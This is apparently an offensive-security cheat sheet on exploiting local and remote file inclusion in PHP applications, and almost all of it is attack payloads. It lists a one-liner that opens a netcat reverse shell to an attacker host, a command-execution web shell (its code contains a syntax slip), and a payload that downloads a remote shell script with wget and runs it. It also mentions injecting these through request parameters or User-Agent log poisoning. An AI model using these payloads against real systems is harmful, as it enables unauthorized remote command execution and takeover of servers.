## Goals
* To inject code into victims with LFI and RFI

## PHP
Can inject into parameters or User-Agent (log possioning)
* `<?php echo shell_exec("nc -nv attacker-ip 4444 -e /bin/bash");?>`
* `<?php echo(exec($GET['cmd')); ?>`
* Download and run `<?php system("wget http://10.10.14.14/shell.txt -O /tmp/shell.php;php /tmp/shell.php");?>`
